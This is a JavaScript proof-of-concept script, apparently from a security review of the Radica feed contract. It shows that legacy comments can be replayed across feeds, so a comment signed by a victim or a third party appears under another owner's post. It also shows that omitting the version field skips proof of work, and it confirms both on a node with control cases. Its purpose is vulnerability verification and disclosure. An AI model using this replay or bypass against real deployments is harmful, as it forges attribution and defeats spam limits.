// Repro: feed-contract legacy (v == None) records in the deployed contract.wasm.
//  A. Profile: the historical `radica/profile/v2` message (no enc_pub) is REJECTED; the deployed
//     legacy message is `radica/profile/v3:...:<enc_pub>:...` and enc_pub IS signed (tamper fails).
//     -> the "profile v2 does not sign enc_pub" lead is a stale doc comment, not a live bug.
//  B. Legacy comments have NO feed owner in the signed message and NO proof of work, so a legacy
//     comment signed for one feed/post id is accepted on ANY other feed with a post of that id,
//     including as a comment authored by a third party (cross-feed attribution replay).
//  C. Control: v3 comments (owner in message) and legacy likes (owner in message) do NOT replay.
//  D. Real node: put feed Y, put feed Z, push the replayed legacy comment into Z via update_state
//     (accepted) and the v3 comment (rejected -> `bad signature`).
import {
  keypair,
  APP,
  WASM,
  validateState,
  saveArtifact,
  nodePut,
  nodeUpdate,
  nodeGet,
  instanceId,
} from "./lib.mjs";
import {
  feedParams,
  feedState,
  makePostV3,
  makeCommentLegacy,
  makeCommentV3,
  makeProfileLegacyV2,
  makeProfileLegacyV3,
  makeProfileV4,
  makeLikeLegacy,
  addComment,
} from "./feed_helpers.mjs";
import fs from "node:fs";
import { execSync } from "node:child_process";
import { verifyFeedProfile, verifyFeedComment } from "/home/maciej/radica/ui/src/feedVerify.ts";

const evidence = { title: "Radica feed contract: legacy (v == None) record handling", wasm: WASM.feed, checks: {} };
const val = (ownerHex, state, app = APP) => validateState(WASM.feed, feedParams(ownerHex, app), Buffer.from(JSON.stringify(state)));

// ---- A. profile -------------------------------------------------------------------------------
{
  const owner = keypair(Buffer.alloc(32, 0x31));
  const victimEnc = "aa".repeat(32);
  const attackerEnc = "bb".repeat(32);
  const enc = "cat".repeat(16).slice(0, 64);
  const v2 = makeProfileLegacyV2(owner, { display_name: "Alice", bio: "bio", avatar_url: "", updated_at: 100 });
  const v3 = makeProfileLegacyV3(owner, { display_name: "Alice", bio: "bio", avatar_url: "", enc_pub: enc, updated_at: 100 });
  const tampered = { ...v3, enc_pub: attackerEnc };
  const v4 = makeProfileV4(owner, { display_name: "Alice", bio: "bio", avatar_url: "", enc_pub: enc, updated_at: 100 });
  const v4tampered = { ...v4, enc_pub: attackerEnc };
  const r = {
    legacy_v2_no_enc_pub_validate: val(owner.pkHex, feedState(owner.pkHex, { profile: v2 })),
    legacy_v3_with_enc_pub_validate: val(owner.pkHex, feedState(owner.pkHex, { profile: v3 })),
    legacy_v3_tampered_enc_pub_validate: val(owner.pkHex, feedState(owner.pkHex, { profile: tampered })),
    v4_validate: val(owner.pkHex, feedState(owner.pkHex, { profile: v4 })),
    v4_tampered_enc_pub_validate: val(owner.pkHex, feedState(owner.pkHex, { profile: v4tampered })),
    client_verifyFeedProfile: {
      legacy_v2: await verifyFeedProfile(owner.pkHex, v2),
      legacy_v3: await verifyFeedProfile(owner.pkHex, v3),
      legacy_v3_tampered_enc_pub: await verifyFeedProfile(owner.pkHex, tampered),
      v4_tampered_enc_pub: await verifyFeedProfile(owner.pkHex, v4tampered),
    },
  };
  evidence.checks.profile = r;
  // wasm string evidence: which profile tags the deployed binary contains
  const strings = execSync(`strings -n 8 ${WASM.feed} | grep -E 'radica/profile/v[0-9]' || true`, { encoding: "utf8" }).trim().split("\n");
  evidence.checks.profile.wasm_profile_tags = strings;
  evidence.checks.profile.note =
    "contract/src/lib.rs:28 documents legacy profile as `radica/profile/v2` without enc_pub, but the code (line 264), " +
    "the client (ui/src/crypto.ts:190-199) and the deployed wasm all use `radica/profile/v3:...:<enc_pub>:<updated_at>` " +
    "and enc_pub is covered by the signature. A real historical v2 record is now rejected by the deployed wasm " +
    "(records-compat gap, no unsigned-field exploit).";
}

// ---- B/C. legacy comment cross-feed replay + v3/like controls ---------------------------------
const victim = keypair(Buffer.alloc(32, 0x41)); // owner of feed Y
const attacker = keypair(Buffer.alloc(32, 0x42)); // owner of feed Z (the attacker's own feed)
const third = keypair(Buffer.alloc(32, 0x43)); // a third-party commenter
const T = 1_700_000_000_000;
const P = "p1";
const postY = makePostV3(victim, { id: P, timestamp: T, caption: "victim post" });
const postZ = makePostV3(attacker, { id: P, timestamp: T, caption: "attacker post with same id" });

// Victim-authored legacy comment on the victim's post (signed without the feed owner in the message)
const victimLegacyComment = makeCommentLegacy(victim, { id: "c1", post_id: P, text: "I do NOT endorse this", timestamp: T + 1 });
// Third-party authored legacy comment
const thirdLegacyComment = makeCommentLegacy(third, { id: "c2", post_id: P, text: "third-party legacy comment", timestamp: T + 2 });
// Control: a v3 comment (signed WITH the feed owner `victim`) from the same feed
const v3Comment = makeCommentV3(third, victim.pkHex, { id: "c3", post_id: P, text: "v3 comment for victim feed", timestamp: T + 3 });
// Control: a legacy like (legacy like message DOES include the feed owner)
const legacyLike = makeLikeLegacy(third, victim.pkHex, P, true, T + 4);

const feedY_victimComment = addComment(feedState(victim.pkHex, { posts: { [P]: structuredClone(postY) } }), P, victimLegacyComment);
const feedZ_victimComment = addComment(feedState(attacker.pkHex, { posts: { [P]: structuredClone(postZ) } }), P, structuredClone(victimLegacyComment));
const feedY_thirdComment = addComment(feedState(victim.pkHex, { posts: { [P]: structuredClone(postY) } }), P, thirdLegacyComment);
const feedZ_thirdComment = addComment(feedState(attacker.pkHex, { posts: { [P]: structuredClone(postZ) } }), P, structuredClone(thirdLegacyComment));
const feedZ_v3Comment = addComment(feedState(attacker.pkHex, { posts: { [P]: structuredClone(postZ) } }), P, v3Comment);
const feedY_v3Comment = addComment(feedState(victim.pkHex, { posts: { [P]: structuredClone(postY) } }), P, v3Comment);
const feedZ_legacyLike = (() => {
  const s = feedState(attacker.pkHex, { posts: { [P]: structuredClone(postZ) } });
  s.posts[P].likes = { [third.pkHex]: legacyLike };
  return s;
})();

evidence.checks.cross_feed = {
  "validate_victim_feed_with_victim_legacy_comment": val(victim.pkHex, feedY_victimComment),
  "validate_attacker_feed_with_REPLAYED_victim_legacy_comment": val(attacker.pkHex, feedZ_victimComment),
  "validate_attacker_feed_with_REPLAYED_thirdparty_legacy_comment": val(attacker.pkHex, feedZ_thirdComment),
  "validate_attacker_feed_with_v3_comment_from_victim_feed_CONTROL": val(attacker.pkHex, feedZ_v3Comment),
  "validate_attacker_feed_with_v3_comment_on_own_feed_CONTROL": val(victim.pkHex, feedY_v3Comment),
  "validate_attacker_feed_with_legacy_like_from_victim_feed_CONTROL": val(attacker.pkHex, feedZ_legacyLike),
  client_verifyFeedComment_on_replayed_legacy: await verifyFeedComment(attacker.pkHex, P, `${victim.pkHex}:c1`, victimLegacyComment),
  client_verifyFeedComment_v3_under_wrong_owner: await verifyFeedComment(attacker.pkHex, P, `${third.pkHex}:c3`, v3Comment),
  note:
    "legacy comment message = `radica/comment/v2:<id>:<post_id>:<author>:<text>:<timestamp>`; no owner, no PoW. " +
    "v3 (`radica/comment/v3`) includes owner. Legacy likes include owner.",
};

// PoW bypass: a fresh legacy comment needs no nonce/PoW; v3 from a non-owner needs 12-bit PoW.
{
  const fresh = makeCommentLegacy(third, { id: "fresh_legacy", post_id: P, text: "brand new comment, free to publish", timestamp: T + 10 });
  const state = addComment(feedState(victim.pkHex, { posts: { [P]: structuredClone(postY) } }), P, fresh);
  // fix the post so its own header is canonical (structuredClone keeps sig etc.)
  const noPowV3 = { id: "fresh_v3", post_id: P, author: third.pkHex, text: "v3 without pow", timestamp: T + 11, sig: "", v: 3, nonce: 0 };
  noPowV3.sig = third.sign(
    (await import("./lib.mjs")).commentMsg3(victim.pkHex, noPowV3),
  );
  const state2 = addComment(feedState(victim.pkHex, { posts: { [P]: structuredClone(postY) } }), P, noPowV3);
  evidence.checks.pow_bypass = {
    fresh_legacy_comment_no_pow_validate: val(victim.pkHex, state),
    fresh_v3_comment_without_12bit_pow_validate: val(victim.pkHex, state2),
    note: "Any NEW entry can just omit `v`: check() uses the legacy message and skips the 12-bit BLAKE3 PoW entirely. Only v3 comments/likes pay proof of work.",
  };
}

// ---- D. real node: update_state accepts the replayed comment, rejects the v3 replay -----------
{
  const paramsV = feedParams(victim.pkHex);
  const paramsA = feedParams(attacker.pkHex);
  const keyV = instanceId(WASM.feed, paramsV);
  const keyA = instanceId(WASM.feed, paramsA);
  const baseY = feedState(victim.pkHex, { posts: { [P]: structuredClone(postY) } });
  baseY.posts[P].comments = {};
  // victim's feed also carries the victim's comment (normal)
  const withCommentY = addComment(structuredClone(baseY), P, victimLegacyComment);
  const baseZ = feedState(attacker.pkHex, { posts: { [P]: structuredClone(postZ) } });
  baseZ.posts[P].comments = {};

  const putY = nodePut(WASM.feed, paramsV, Buffer.from(JSON.stringify(withCommentY)));
  const putZ = nodePut(WASM.feed, paramsA, Buffer.from(JSON.stringify(baseZ)));
  const getY0 = nodeGet(keyV);
  const getZ0 = nodeGet(keyA);

  // delta for Z: same post id, the replayed legacy comment
  const deltaReplay = feedState(attacker.pkHex, { posts: { [P]: { ...structuredClone(postZ), comments: { [`${victim.pkHex}:c1`]: victimLegacyComment } } } });
  const updReplay = nodeUpdate(keyA, Buffer.from(JSON.stringify(deltaReplay)));
  const getZ1 = nodeGet(keyA);
  const z1 = getZ1.exists ? JSON.parse(getZ1.bytes.toString("utf8")) : null;

  // v3 control: replay the v3 comment into Z -> must be rejected by check_comment
  const deltaV3 = feedState(attacker.pkHex, { posts: { [P]: { ...structuredClone(postZ), comments: { [`${third.pkHex}:c3`]: v3Comment } } } });
  const updV3 = nodeUpdate(keyA, Buffer.from(JSON.stringify(deltaV3)));
  const getZ2 = nodeGet(keyA);
  const z2 = getZ2.exists ? JSON.parse(getZ2.bytes.toString("utf8")) : null;

  // legacy like control (owner in message) -> rejected
  const deltaLike = feedState(attacker.pkHex, { posts: { [P]: { ...structuredClone(postZ), likes: { [third.pkHex]: legacyLike } } } });
  const updLike = nodeUpdate(keyA, Buffer.from(JSON.stringify(deltaLike)));
  const getZ3 = nodeGet(keyA);
  const z3 = getZ3.exists ? JSON.parse(getZ3.bytes.toString("utf8")) : null;

  evidence.checks.node = {
    feedY_key: keyV,
    feedZ_key: keyA,
    putY: { status: putY.status, key_printed: putY.printedKey, stdout: putY.stdout.trim().split("\n").slice(-2).join("\n") },
    putZ: { status: putZ.status, key_printed: putZ.printedKey, stdout: putZ.stdout.trim().split("\n").slice(-2).join("\n") },
    y_has_victim_comment: !!getY0.bytes?.toString().includes("I do NOT endorse this"),
    z_before: z1 ? "fetched" : "missing",
    update_replay_legacy: {
      status: updReplay.status,
      stdout: updReplay.stdout.trim().split("\n").slice(-3).join("\n"),
      stderr: updReplay.stderr.trim().slice(-400),
    },
    z_after_replay_has_victim_comment: !!z1?.posts?.[P]?.comments?.[`${victim.pkHex}:c1`],
    z_after_replay_comment: z1?.posts?.[P]?.comments?.[`${victim.pkHex}:c1`] ?? null,
    z_before_len: getZ0.bytes?.length ?? null,
    update_replay_v3_control: {
      status: updV3.status,
      stdout: updV3.stdout.trim().split("\n").slice(-4).join("\n"),
      stderr: updV3.stderr.trim().slice(-600),
    },
    z_after_v3_control_has_comment: !!z2?.posts?.[P]?.comments?.[`${third.pkHex}:c3`],
    update_replay_legacy_like_control: {
      status: updLike.status,
      stdout: updLike.stdout.trim().split("\n").slice(-4).join("\n"),
      stderr: updLike.stderr.trim().slice(-600),
    },
    z_after_like_control_has_like: !!z3?.posts?.[P]?.likes?.[third.pkHex],
    state_hashes: {
      z_after_replay_sha256: z1 ? (await import("node:crypto")).createHash("sha256").update(getZ1.bytes).digest("hex") : null,
    },
  };
}

const out = saveArtifact("feed-legacy.json", evidence);
console.log("saved", out);
console.log(JSON.stringify({
  profile: {
    v2_no_enc: evidence.checks.profile.legacy_v2_no_enc_pub_validate.valid,
    v3_enc: evidence.checks.profile.legacy_v3_with_enc_pub_validate.valid,
    v3_tampered_enc: evidence.checks.profile.legacy_v3_tampered_enc_pub_validate.valid,
    client: evidence.checks.profile.client_verifyFeedProfile,
  },
  cross_feed: Object.fromEntries(Object.entries(evidence.checks.cross_feed).filter(([k]) => k.startsWith("validate") || k.startsWith("client")).map(([k, v]) => [k, v.valid ?? v])),
  pow_bypass: { legacy_no_pow: evidence.checks.pow_bypass.fresh_legacy_comment_no_pow_validate.valid, v3_without_pow: evidence.checks.pow_bypass.fresh_v3_comment_without_12bit_pow_validate.valid },
  node: {
    replay_legacy_status: evidence.checks.node.update_replay_legacy.status,
    z_has_replayed_victim_comment: evidence.checks.node.z_after_replay_has_victim_comment,
    v3_control_status: evidence.checks.node.update_replay_v3_control.status,
    like_control_status: evidence.checks.node.update_replay_legacy_like_control.status,
  },
}, null, 2));
